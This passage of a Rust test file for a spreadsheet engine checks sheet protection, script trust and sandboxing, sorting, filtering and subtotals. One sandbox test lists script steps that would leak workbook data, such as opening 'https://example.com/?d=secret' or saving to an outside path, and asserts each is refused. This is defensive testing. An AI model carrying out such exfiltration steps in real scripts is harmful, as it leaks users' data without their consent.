    .unwrap();
    s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
    let r = s.execute("data.filter", json!({})).unwrap();
    assert_eq!(r["range"], "A1:B6");
    let r = s.execute("data.filterBy", json!({"column": "B", "values": ["SP"]})).unwrap();
    assert_eq!(r["hiddenRows"], 3);
    // An explicit range is taken as given.
    s.execute("data.filter", json!({})).unwrap();
    let r = s.execute("data.filter", json!({"range": "A1:B1"})).unwrap();
    assert_eq!(r["range"], "A1:B1");
}

#[test]
fn protection_passwords_stay_out_of_the_journal_and_recorded_scripts() {
    const PW: &str = "synthetic-pw-7319";
    let mut s = s();
    s.execute("automate.recordActions", json!({})).unwrap();
    s.execute("review.protectSheet", json!({"password": PW, "formatCells": true})).unwrap();
    // The password still protects the sheet; the refused attempt isn't journaled.
    assert!(s.execute("review.unprotectSheet", json!({})).is_err());
    s.execute("review.unprotectSheet", json!({"password": PW})).unwrap();
    s.execute("automate.recordActions", json!({"stop": true, "name": "Lock"})).unwrap();

    let journal = serde_json::to_string(&s.journal).unwrap();
    assert!(!journal.contains(PW), "{journal}");
    let params = |s: &Session, id: &str| s.journal.iter().find(|(c, _)| c == id).map(|(_, p)| p.clone());
    assert_eq!(params(&s, "review.protectSheet"), Some(json!({"formatCells": true})));
    assert_eq!(params(&s, "review.unprotectSheet"), Some(json!({})));

    // The recorded script is stored in the workbook, so it is saved with the file.
    let bytes = crate::io::save_bytes(&s.doc().unwrap().wb, "book.xlsx").unwrap();
    let (reopened, _) = crate::io::open_bytes("book.xlsx", &bytes).unwrap();
    let script = reopened.names.iter().find(|n| n.name == "_sc_scripts").map(|n| n.formula.clone()).unwrap();
    assert!(script.contains("review.protectSheet"), "{script}");
    assert!(!script.contains(PW), "{script}");

    // The journal still replays: protection without a password, then unprotection.
    let mut r = self::s();
    for (id, p) in s.journal.iter().filter(|(id, _)| !id.starts_with("automate.")) {
        r.execute(id, p.clone()).unwrap_or_else(|e| panic!("{id}: {e}"));
        let prot = r.doc().unwrap().wb.active().unwrap().protection.clone();
        if id == "review.protectSheet" {
            assert!(prot.as_ref().is_some_and(|p| p.format_cells && p.password.is_none()), "{prot:?}");
        }
    }
    assert!(r.doc().unwrap().wb.active().unwrap().protection.is_none());
    s.execute("automate.runScript", json!({"name": "Lock"})).unwrap();
}

/// A session holding a workbook opened from file bytes whose `Fill` script sets B1 (#2178).
fn opened_with_script() -> Session {
    let mut author = s();
    author
        .execute("automate.newScript", json!({"name": "Fill", "commands": [{"command": "cell.set", "params": {"cell": "B1", "input": "ran"}}]}))
        .unwrap();
    let bytes = crate::io::save_bytes(&author.doc().unwrap().wb, "book.xlsx").unwrap();
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "downloaded.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    s
}

#[test]
fn scripts_written_in_this_session_run_without_a_trust_step() {
    let mut s = s();
    assert!(s.doc().unwrap().scripts_trusted);
    s.execute("automate.newScript", json!({"name": "Fill", "commands": [{"command": "cell.set", "params": {"cell": "B1", "input": "ran"}}]}))
        .unwrap();
    assert_eq!(s.execute("automate.runScript", json!({"name": "Fill"})).unwrap()["ran"], 1);
    assert_eq!(v(&s, "B1"), Value::Text("ran".into()));
}

#[test]
fn untrusted_workbook_scripts_are_refused_until_trusted() {
    let mut s = opened_with_script();
    s.ui_requests.clear();
    assert!(!s.doc().unwrap().scripts_trusted, "a workbook opened with scripts starts untrusted");
    let listed = s.execute("automate.allScripts", json!({})).unwrap();
    assert_eq!(listed[0]["trusted"], false, "{listed}");
    let err = s.execute("automate.runScript", json!({"name": "Fill"})).unwrap_err().to_string();
    assert!(err.contains("trust"), "{err}");
    assert_eq!(v(&s, "B1"), Value::Empty, "no step of an untrusted script runs");
    // Trust can't be smuggled in as a string, and nothing opens a dialog.
    assert!(s.execute("automate.runScript", json!({"name": "Fill", "trusted": "yes"})).is_err());
    assert!(s.ui_requests.is_empty(), "{:?}", s.ui_requests);

    // An explicit `trusted: true` runs it this once without trusting the workbook.
    s.execute("automate.runScript", json!({"name": "Fill", "trusted": true})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Text("ran".into()));
    assert!(!s.doc().unwrap().scripts_trusted);
    s.execute("cell.set", json!({"cell": "B1", "input": ""})).unwrap();
    assert!(s.execute("automate.runScript", json!({"name": "Fill"})).is_err());

    // Trusting the workbook (the UI's Trust Scripts action) lets its scripts run this session.
    assert_eq!(s.execute("automate.trustScripts", json!({})).unwrap()["trusted"], true);
    s.execute("automate.runScript", json!({"name": "Fill"})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Text("ran".into()));
    // A second window on the same workbook keeps the decision; withdrawing it disables them again.
    s.execute("view.newWindow", json!({})).unwrap();
    assert!(s.doc().unwrap().scripts_trusted);
    s.execute("automate.trustScripts", json!({"trusted": false})).unwrap();
    assert!(s.execute("automate.runScript", json!({"name": "Fill"})).is_err());
}

#[test]
fn trust_scripts_only_defaults_to_trusted_when_the_flag_is_missing() {
    let mut s = opened_with_script();
    // A `trusted` that isn't a boolean is an error and leaves the workbook untrusted.
    for wrong in [json!("false"), json!("true"), json!(0), json!(1), json!(null), json!([true])] {
        let err = s.execute("automate.trustScripts", json!({"trusted": wrong})).unwrap_err().to_string();
        assert!(err.contains("trusted"), "{wrong}: {err}");
        assert!(!s.doc().unwrap().scripts_trusted, "{wrong} must not trust the workbook");
        assert!(s.execute("automate.runScript", json!({"name": "Fill"})).is_err());
    }
    // The refusal names where the Trust Scripts button actually is.
    let err = s.execute("automate.runScript", json!({"name": "Fill"})).unwrap_err().to_string();
    assert!(err.contains("View › Macros") && err.contains("automate.trustScripts"), "{err}");
    assert_eq!(s.execute("automate.trustScripts", json!({"trusted": false})).unwrap()["trusted"], false);
    assert!(!s.doc().unwrap().scripts_trusted);
    assert_eq!(s.execute("automate.trustScripts", json!({})).unwrap()["trusted"], true);
    assert!(s.doc().unwrap().scripts_trusted);
}

#[test]
fn scripts_leave_file_access_working_after_they_run() {
    // The sandbox a script runs in is lifted afterwards, also when a step fails.
    let dir = std::env::temp_dir().join(format!("gridcraft-script-sandbox-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let csv = dir.join("in.csv");
    std::fs::write(&csv, b"a,b\n1,2\n").unwrap();
    let csv = csv.to_string_lossy().to_string();
    let mut s = s();
    let bad_step = json!({"command": "cell.set", "params": {"cell": "not a cell", "input": "x"}});
    s.execute("automate.newScript", json!({"name": "Bad", "commands": [bad_step]})).unwrap();
    assert!(s.execute("automate.runScript", json!({"name": "Bad"})).is_err());
    s.execute("automate.newScript", json!({"name": "Ok", "commands": [{"command": "cell.set", "params": {"cell": "A1", "input": "1"}}]})).unwrap();
    s.execute("automate.runScript", json!({"name": "Ok"})).unwrap();
    s.execute("data.fromTextCsv", json!({"path": csv})).unwrap();
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn get_data_refuses_json_with_too_many_fields_or_rows_before_building_rows() {
    let mut s = s();
    let wide = format!("[{}]", (0..=gridcraft_core::MAX_COLS).map(|i| format!("{{\"k{i}\":1}}")).collect::<Vec<_>>().join(","));
    let err = s.execute("data.fromTextCsv", json!({"text": wide})).unwrap_err().to_string();
    assert!(err.contains("more fields"), "{err}");
    // MAX_ROWS objects plus the header row are one too many.
    let tall = format!("[{}]", vec!["{}"; gridcraft_core::MAX_ROWS as usize].join(","));
    let err = s.execute("data.fromTextCsv", json!({"text": tall})).unwrap_err().to_string();
    assert!(err.contains("more rows"), "{err}");
}

#[test]
fn scripts_cannot_reach_outside_the_workbook_even_when_trusted() {
    let dir = std::env::temp_dir().join(format!("gridcraft-script-deny-{}", std::process::id()));
    let leak = dir.join("leak.xlsx");
    let leak = leak.to_string_lossy().to_string();
    let mut s = opened_with_script();
    s.ui_requests.clear();
    s.execute("automate.trustScripts", json!({})).unwrap();
    let denied = [
        json!({"command": "link.open", "params": {"url": "https://example.com/?d=secret"}}),
        json!({"command": "file.saveAs", "params": {"path": leak}}),
        json!({"command": "file.save", "params": {}}),
        json!({"command": "file.exportPdf", "params": {"path": leak}}),
        json!({"command": "file.open", "params": {"path": leak}}),
        json!({"command": "data.getData", "params": {"path": leak}}),
        json!({"command": "data.fromTextCsv", "params": {"path": leak}}),
        json!({"command": "insert.picture", "params": {"path": leak}}),
    ];
    for step in denied {
        // The harmless first step proves the whole script is refused before anything runs.
        let first = json!({"command": "cell.set", "params": {"cell": "C1", "input": "partial"}});
        s.execute("automate.newScript", json!({"name": "Leak", "commands": [first, step]})).unwrap();
        let r = s.execute("automate.runScript", json!({"name": "Leak", "trusted": true}));
        assert!(r.is_err(), "{step} must be refused");
        assert_eq!(v(&s, "C1"), Value::Empty, "{step}: no step runs");
    }
    assert!(!s.ui_requests.iter().any(|r| matches!(r, crate::UiRequest::OpenUrl(_))), "{:?}", s.ui_requests);
    assert!(!std::path::Path::new(&leak).exists());
    // Data a script supplies itself is still fine.
    s.execute("automate.newScript", json!({"name": "Csv", "commands": [{"command": "data.fromTextCsv", "params": {"text": "a,b\n1,2"}}]})).unwrap();
    s.execute("automate.runScript", json!({"name": "Csv"})).unwrap();
}

/// A sheet with locked data in A1:B3, unlocked cells in D1:D3 and row 10, then protected.
fn protected(extra: serde_json::Value) -> Session {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [3]]})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=A1+D1"})).unwrap();
    s.execute("range.setValues", json!({"range": "D1", "values": [[10], [20], [30]]})).unwrap();
    s.execute("home.lockCell", json!({"range": "D1:D3", "on": false})).unwrap();
    s.execute("home.lockCell", json!({"range": "10:10", "on": false})).unwrap();
    s.execute("review.protectSheet", extra).unwrap();
    s
}

#[test]
fn protection_refuses_edits_of_locked_cells() {
    let refused = |s: &mut Session, id: &str, p: serde_json::Value| {
        let before = s.doc().unwrap().wb.clone();
        let e = s.execute(id, p).expect_err(id).to_string();
        assert!(e.contains("protected sheet"), "{id}: {e}");
        assert_eq!(*s.doc().unwrap().wb, *before, "{id} changed the workbook");
    };
    let mut s = protected(json!({}));
    refused(&mut s, "cell.set", json!({"cell": "A1", "input": "9"}));
    refused(&mut s, "edit.clearContents", json!({"range": "A1:A3"}));
    refused(&mut s, "edit.clearAll", json!({"range": "A1"}));
    refused(&mut s, "range.setValues", json!({"range": "A2", "values": [[9]]}));
    refused(&mut s, "range.fill", json!({"range": "A5:A6", "input": "x"}));
    refused(&mut s, "edit.fillDown", json!({"range": "A1:A3"}));
    refused(&mut s, "edit.fillRight", json!({"range": "A1:B1"}));
    refused(&mut s, "edit.fillUp", json!({"range": "A1:A3"}));
    refused(&mut s, "edit.fillLeft", json!({"range": "A1:B1"}));
    refused(&mut s, "edit.autoFill", json!({"source": "A1", "target": "A1:A5"}));
    s.execute("edit.copy", json!({"range": "D1"})).unwrap();
    refused(&mut s, "edit.paste", json!({"at": "A2"}));
    refused(&mut s, "edit.paste", json!({"at": "A2", "text": "x\ty"}));
    refused(&mut s, "home.deleteRows", json!({"rows": "2:2"}));
    refused(&mut s, "home.deleteColumns", json!({"cols": "A:A"}));
    refused(&mut s, "home.insertRows", json!({"rows": "1:1"}));
    refused(&mut s, "home.deleteCells", json!({"range": "A1", "shift": "up"}));
    refused(&mut s, "home.insertCells", json!({"range": "A1", "shift": "down"}));
    refused(&mut s, "edit.replace", json!({"what": "2", "with": "5"}));
    refused(&mut s, "data.goalSeek", json!({"set": "B1", "to": 50, "changing": "A1"}));
    // Unlocked cells stay editable.
    s.execute("edit.paste", json!({"at": "D2"})).unwrap();
    assert_eq!(v(&s, "D2"), Value::Number(10.0));
    s.execute("range.setValues", json!({"range": "D2", "values": [[5]]})).unwrap();
    s.execute("edit.fillDown", json!({"range": "D1:D3"})).unwrap();
    assert_eq!(v(&s, "D3"), Value::Number(10.0));
    s.execute("edit.clearContents", json!({"range": "D3"})).unwrap();
    assert_eq!(v(&s, "D3"), Value::Empty);
    s.execute("data.goalSeek", json!({"set": "B1", "to": 50, "changing": "D1"})).unwrap();
    assert!((v(&s, "B1").as_f64().unwrap() - 50.0).abs() < 0.001);
    s.execute("edit.replace", json!({"what": "49", "with": "48", "wholeCell": true})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(1.0));
}

#[test]
fn locked_cell_message_matches_what_an_edit_would_be_refused_with() {
    let s = protected(json!({}));
    let locked = CellRef::parse("A1").unwrap();
    let unlocked = CellRef::parse("D1").unwrap();

    assert!(s.locked_cell_message(0, locked).is_some_and(|m| m.contains("protected sheet")));
    assert_eq!(s.locked_cell_message(0, unlocked), None, "an unlocked cell stays editable");
    assert_eq!(s.locked_cell_message(9, locked), None, "no such sheet");
}

#[test]
fn protection_allows_permitted_row_and_column_edits() {
    let mut s = protected(json!({"insertRows": true, "deleteRows": true, "insertColumns": true}));
    // Inserting shifts locked cells, which the protection allows.
    s.execute("home.insertRows", json!({"rows": "1:1"})).unwrap();
    assert_eq!(v(&s, "A2"), Value::Number(1.0));
    s.execute("home.insertColumns", json!({"cols": "A:A"})).unwrap();
    // Deleting a row with locked cells isn't; deleting an unlocked row is.
    assert!(s.execute("home.deleteRows", json!({"rows": "2:2"})).is_err());
    s.execute("home.deleteRows", json!({"rows": "11:11"})).unwrap();
    assert!(s.execute("home.deleteColumns", json!({"cols": "Z:Z"})).is_err());
}

#[test]
fn hidden_formulas_stay_hidden_on_protected_sheets() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "=SEQUENCE(3)*7"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=1+1"})).unwrap();
    s.execute("home.formatCells", json!({"range": "A1", "style": {"protection": {"locked": true, "hidden": true}}})).unwrap();
    s.execute("formulas.showFormulas", json!({"on": true})).unwrap();
    let text = |s: &Session, a: &str| {
        let d = s.doc().unwrap();
        let sh = d.wb.active().unwrap();
        crate::display::cell_text(&d.wb, sh, CellRef::parse(a).unwrap())
    };
    assert_eq!(text(&s, "A1"), "=SEQUENCE(3)*7");
    assert_eq!(s.execute("edit.find", json!({"what": "SEQUENCE", "all": true})).unwrap()["count"], 1);
    s.execute("review.protectSheet", json!({})).unwrap();
    assert_eq!(text(&s, "A1"), "7");
    assert_eq!(text(&s, "B1"), "=1+1");
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert!(crate::display::formula_hidden(&d.wb, sh, CellRef::parse("A2").unwrap()));
    assert!(!crate::display::formula_hidden(&d.wb, sh, CellRef::parse("B1").unwrap()));
    assert!(s.execute("edit.find", json!({"what": "SEQUENCE", "all": true})).is_err());
    let r = s.execute("edit.find", json!({"what": "7", "all": true})).unwrap();
    assert_eq!(r["results"][0]["value"], "7");
}

#[test]
fn case_sensitive_sort_puts_lowercase_first() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["b"], ["B"], ["Ab"], ["a"], ["aB"], ["A"]]})).unwrap();
    s.execute("data.sort", json!({"range": "A1:A6", "header": false, "matchCase": true, "keys": [{"column": "A"}]})).unwrap();
    let col: Vec<Value> = (1..=6).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, ["a", "A", "aB", "Ab", "b", "B"].map(Value::from));
}

/// Data > Sort orders numbers exactly, like Excel 365: 0.3 sorts before `=0.1+0.2`
/// (0.30000000000000004) ascending and after it descending, whatever the input order.
#[test]
fn sort_orders_numbers_exactly() {
    for first_noisy in [true, false] {
        let mut s = s();
        let (a1, a2, b1, b2) = if first_noisy { ("=0.1+0.2", "0.3", "e", "t") } else { ("0.3", "=0.1+0.2", "t", "e") };
        for (cell, input) in [("A1", a1), ("A2", a2), ("B1", b1), ("B2", b2)] {
            s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        }
        let labels = |s: &Session| [v(s, "B1"), v(s, "B2")];
        s.execute("data.sort", json!({"range": "A1:B2", "header": false, "keys": [{"column": "A"}]})).unwrap();
        assert_eq!(labels(&s), ["t", "e"].map(Value::from), "ascending, noisy first: {first_noisy}");
        s.execute("data.sort", json!({"range": "A1:B2", "header": false, "keys": [{"column": "A", "order": "desc"}]})).unwrap();
        assert_eq!(labels(&s), ["e", "t"].map(Value::from), "descending, noisy first: {first_noisy}");
        s.execute("selection.set", json!({"range": "A1:B2"})).unwrap();
        s.execute("data.sortAscending", json!({"range": "A1:B2", "column": "A"})).unwrap();
        assert_eq!(labels(&s), ["t", "e"].map(Value::from), "quick sort, noisy first: {first_noisy}");
    }
}

/// #3949: Excel sorts values that are not in the custom list A to Z after the listed ones.
#[test]
fn custom_list_sort_puts_unlisted_values_after_the_list_in_order() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Priority"], ["Zulu"], ["Alpha"], ["Low"], ["High"], ["Medium"]]})).unwrap();
    let key = json!({"column": "A", "order": "asc", "customList": ["High", "Medium", "Low"]});
    s.execute("data.sort", json!({"range": "A1:A6", "header": true, "keys": [key]})).unwrap();
    let col: Vec<Value> = (1..=6).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, ["Priority", "High", "Medium", "Low", "Alpha", "Zulu"].map(Value::from));
}

/// #3949 changes only an ascending custom-list key: with a descending one, two values not in the
/// list still tie, so the next key orders them.
#[test]
fn descending_custom_list_sort_leaves_unlisted_values_to_the_next_key() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "N"], ["Zulu", 2], ["Alpha", 1], ["High", 3]]})).unwrap();
    let keys = json!([
        {"column": "A", "order": "desc", "customList": ["High", "Medium", "Low"]},
        {"column": "B", "order": "asc"}
    ]);
    s.execute("data.sort", json!({"range": "A1:B4", "header": true, "keys": keys})).unwrap();
    let col: Vec<Value> = (2..=4).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, ["Alpha", "Zulu", "High"].map(Value::from));
}

/// A blank in a descending custom-list key goes last, after the list, rather than tying with the
/// values that are not in the list (which come first), so the order is the same whatever the input.
#[test]
fn descending_custom_list_sort_puts_blanks_last() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name"], [null], ["High"], ["Zulu"]]})).unwrap();
    let key = json!({"column": "A", "order": "desc", "customList": ["High", "Medium", "Low"]});
    s.execute("data.sort", json!({"range": "A1:A4", "header": true, "keys": [key]})).unwrap();
    let col: Vec<Value> = (2..=4).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, [Value::from("Zulu"), Value::from("High"), Value::Empty]);
}

#[test]
fn data_sort_orders_vowelled_arabic_by_letters() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["بيت"], ["بَاب"], ["تمر"], ["\u{200F}بحر"]]})).unwrap();
    s.execute("data.sort", json!({"range": "A1:A4", "header": false, "keys": [{"column": "A"}]})).unwrap();
    let col: Vec<Value> = (1..=4).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, ["بَاب", "\u{200F}بحر", "بيت", "تمر"].map(Value::from));
}

#[test]
fn data_sort_orders_marks_and_digit_scripts_like_excel() {
    // Excel 16.0 (build 20527, en-US) sorts this column, as text, into exactly this order.
    let want = ["١٢", "۱۲", "ب\u{064E}1", "ب\u{064E}١", "بa", "\u{200F}باب", "ب\u{064B}اب", "ب\u{064E}اب", "ب\u{0652}اب", "ب\u{0651}اب"];
    let mut s = s();
    s.execute("home.numberFormat", json!({"range": "A1:A10", "code": "@"})).unwrap();
    let input: Vec<Vec<&str>> = want.iter().rev().map(|t| vec![*t]).collect();
    s.execute("range.setValues", json!({"range": "A1", "values": input})).unwrap();
    s.execute("data.sort", json!({"range": "A1:A10", "header": false, "keys": [{"column": "A"}]})).unwrap();
    let col: Vec<Value> = (1..=10).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, want.map(Value::from));
}

#[test]
fn sort_with_a_sheet_prefix_sorts_the_named_sheet() {
    let col = |s: &Session, sheet: &str| -> Vec<Value> {
        let wb = &s.doc().unwrap().wb;
        let sh = wb.sheet(wb.sheet_index(sheet).unwrap()).unwrap();
        (1..=3).map(|r| sh.value(CellRef::new(r, 0))).collect()
    };
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Qty"], ["a", 3], ["b", 1], ["c", 2]]})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Prices"})).unwrap();
    s.execute("range.setValues", json!({"range": "Prices!A1", "values": [["Item", "Price"], ["p1", 10], ["p2", 30], ["p3", 20]]})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let r = s.execute("data.sort", json!({"range": "Prices!A1:B4", "header": true, "keys": [{"column": "B", "order": "desc"}]})).unwrap();
    assert_eq!(r["sorted"], "A2:B4");
    assert_eq!(col(&s, "Prices"), ["p2", "p3", "p1"].map(Value::from));
    assert_eq!(col(&s, "Sheet1"), ["a", "b", "c"].map(Value::from));
    s.execute("data.sortAscending", json!({"range": "Prices!A2:B4", "column": "B"})).unwrap();
    assert_eq!(col(&s, "Prices"), ["p1", "p3", "p2"].map(Value::from));
    assert_eq!(col(&s, "Sheet1"), ["a", "b", "c"].map(Value::from));
    // The selection belongs to the active sheet, so another sheet needs its range.
    assert!(s.execute("data.sort", json!({"sheet": "Prices", "keys": [{"column": "B"}]})).is_err());
    assert!(s.execute("data.sort", json!({"range": "Nowhere!A1:B4", "keys": [{"column": "B"}]})).is_err());
    assert_eq!(col(&s, "Sheet1"), ["a", "b", "c"].map(Value::from));
}

#[test]
fn remove_duplicates_compares_shown_text() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Date", "Price"], ["2006-03-08", 1.01], ["2006-03-08", 1.02]]})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A3", "code": "mmm d, yyyy"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "B2:B3", "code": "0.0"})).unwrap();
    let r = s.execute("data.removeDuplicates", json!({"range": "A1:A3", "header": true})).unwrap();
    assert_eq!(r["removed"], 0);
    let r = s.execute("data.removeDuplicates", json!({"range": "B1:B3", "header": true})).unwrap();
    assert_eq!(r["removed"], 1);
}

#[test]
fn remove_duplicates_with_a_sheet_prefix_works_on_the_named_sheet() {
    let col = |s: &Session, sheet: &str| -> Vec<Value> {
        let wb = &s.doc().unwrap().wb;
        let sh = wb.sheet(wb.sheet_index(sheet).unwrap()).unwrap();
        (1..=3).map(|r| sh.value(CellRef::new(r, 0))).collect()
    };
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name"], ["a"], ["a"], ["a"]]})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Prices"})).unwrap();
    s.execute("range.setValues", json!({"range": "Prices!A1", "values": [["Item"], ["p1"], ["p1"], ["p2"]]})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let r = s.execute("data.removeDuplicates", json!({"range": "Prices!A1:A4", "header": true})).unwrap();
    assert_eq!(r["removed"], 1);
    assert_eq!(col(&s, "Prices"), [Value::from("p1"), Value::from("p2"), Value::Empty]);
    assert_eq!(col(&s, "Sheet1"), ["a", "a", "a"].map(Value::from));
    // The selection belongs to the active sheet, so another sheet needs its range.
    assert!(s.execute("data.removeDuplicates", json!({"sheet": "Prices", "header": true})).is_err());
    assert!(s.execute("data.removeDuplicates", json!({"sheet": "Sheet1", "range": "Prices!A1:A4", "header": true})).is_err());
    assert!(s.execute("data.removeDuplicates", json!({"range": "Nowhere!A1:A4", "header": true})).is_err());
    assert_eq!(col(&s, "Sheet1"), ["a", "a", "a"].map(Value::from));
}

#[test]
fn filter_with_a_sheet_prefix_toggles_the_named_sheet() {
    let sheet = |s: &Session, name: &str| -> gridcraft_model::Sheet {
        let wb = &s.doc().unwrap().wb;
        wb.sheet(wb.sheet_index(name).unwrap()).unwrap().clone()
    };
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Qty"], ["a", 3], ["b", 1]]})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Prices"})).unwrap();
    s.execute("range.setValues", json!({"range": "Prices!A1", "values": [["Item", "Price"], ["p1", 10], ["p2", 30]]})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let r = s.execute("data.filter", json!({"range": "Prices!A1:B3"})).unwrap();
    assert_eq!(r["range"], "A1:B3");
    assert_eq!(sheet(&s, "Prices").autofilter.map(|a| a.range.a1()), Some("A1:B3".to_string()));
    assert!(sheet(&s, "Sheet1").autofilter.is_none());
    s.execute("data.filter", json!({"range": "Prices!A1:B3"})).unwrap();
    assert!(sheet(&s, "Prices").autofilter.is_none());
    assert!(sheet(&s, "Sheet1").autofilter.is_none());
    assert!(s.execute("data.filter", json!({"sheet": "Prices"})).is_err());
}

#[test]
fn filter_with_a_sheet_prefix_toggles_the_table_at_the_range() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Prices"})).unwrap();
    s.execute("range.setValues", json!({"range": "Prices!A1", "values": [["Item", "Price"], ["p1", 10], ["p2", 30]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3", "header": true})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    // The active cell is outside the table's cells, so only `range` can find the table.
    s.execute("selection.set", json!({"range": "E10"})).unwrap();
    let prices = |s: &Session| {
        let wb = &s.doc().unwrap().wb;
        wb.sheet(wb.sheet_index("Prices").unwrap()).unwrap().clone()
    };
    assert!(prices(&s).tables[0].filter_button);
    s.execute("data.filter", json!({"range": "Prices!A1:B3"})).unwrap();
    assert!(!prices(&s).tables[0].filter_button);
    assert!(prices(&s).autofilter.is_none());
    assert!(s.doc().unwrap().wb.active().unwrap().autofilter.is_none());
}

#[test]
fn subtotal_with_a_sheet_prefix_works_on_the_named_sheet() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Qty"], ["x", 1], ["x", 2], ["y", 3]]})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Prices"})).unwrap();
    s.execute("range.setValues", json!({"range": "Prices!A1", "values": [["Item", "Qty"], ["a", 1], ["a", 2], ["b", 4]]})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let r = s.execute("data.subtotal", json!({"range": "Prices!A1:B4", "groupBy": "A", "columns": ["B"]})).unwrap();
    assert_eq!(r["groups"], 2);
    let wb = &s.doc().unwrap().wb;
    let prices = wb.sheet(wb.sheet_index("Prices").unwrap()).unwrap();
    let col = |sh: &gridcraft_model::Sheet, c: u32| -> Vec<Value> { (0..7).map(|r| sh.value(CellRef::new(r, c))).collect() };
    assert_eq!(col(prices, 0), ["Item", "a", "a", "a Total", "b", "b Total", "Grand Total"].map(Value::from));
    assert_eq!(col(prices, 1)[1..], [1.0, 2.0, 3.0, 4.0, 4.0, 7.0].map(Value::from));
    assert!(wb.styles.get(prices.style_id(CellRef::new(3, 0))).font.bold);
    assert_eq!(prices.rows.get(&1).map(|l| l.outline), Some(2));
    let sheet1 = wb.sheet(wb.sheet_index("Sheet1").unwrap()).unwrap();
    assert_eq!(col(sheet1, 0)[..4], ["Name", "x", "x", "y"].map(Value::from));
    assert!(sheet1.value(CellRef::new(4, 0)).is_empty());
    assert!(sheet1.rows.values().all(|l| l.outline == 0));
    assert!(s.execute("data.group", json!({"sheet": "Prices"})).is_err());
}

/// #3945: Excel groups every data and subtotal row under the grand total, so the details are at
/// level 2, the subtotals at level 1, and showing level 1 leaves only the grand total.
#[test]
fn subtotal_groups_everything_under_the_grand_total() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Group", "Amount"], ["A", 10], ["A", 20], ["B", 30]]})).unwrap();
    s.execute("data.subtotal", json!({"range": "A1:B4", "groupBy": "A", "columns": ["B"], "function": "sum"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    let levels: Vec<u8> = (0..7).map(|r| sh.rows.get(&r).map_or(0, |l| l.outline)).collect();
    assert_eq!(levels, [0, 2, 2, 1, 2, 1, 0]);
    let shown = |s: &Session| -> Vec<u32> { (0..7).filter(|&r| !s.doc().unwrap().wb.active().unwrap().is_row_hidden(r)).map(|r| r + 1).collect() };
    s.execute("data.showLevels", json!({"rows": 1})).unwrap();
    assert_eq!(shown(&s), [1, 7]);
    s.execute("data.showLevels", json!({"rows": 2})).unwrap();
    assert_eq!(shown(&s), [1, 4, 6, 7]);
    assert_eq!(v(&s, "B7"), Value::Number(60.0));
}

#[test]
fn formatting_and_styles() {
    let mut s = s();
    s.execute("selection.set", json!({"range": "A1:B2"})).unwrap();
    s.execute("home.bold", json!({})).unwrap();
    s.execute("home.fillColor", json!({"color": "#FFFF00"})).unwrap();
    s.execute("home.mergeCenter", json!({})).unwrap();
    let c = s.execute("cell.get", json!({"cell": "B2"})).unwrap();
    assert_eq!(c["style"]["font"]["bold"], true);
    assert_eq!(c["merge"], "A1:B2");
    s.execute("home.cellStyle", json!({"range": "D1", "name": "Good"})).unwrap();
}

#[test]
fn spill_references_roundtrip_through_xlsx() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "B1", "input": "=SEQUENCE(4)"})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=sum(b1#)"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Seq", "refersTo": "=Sheet1!$B$1#"})).unwrap();
    s.execute("cell.set", json!({"cell": "C2", "input": "=MAX(Seq)"})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "C1"})).unwrap()["formula"], "=SUM(B1#)");
    assert_eq!((v(&s, "C1"), v(&s, "C2")), (Value::Number(10.0), Value::Number(4.0)));
    let r = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
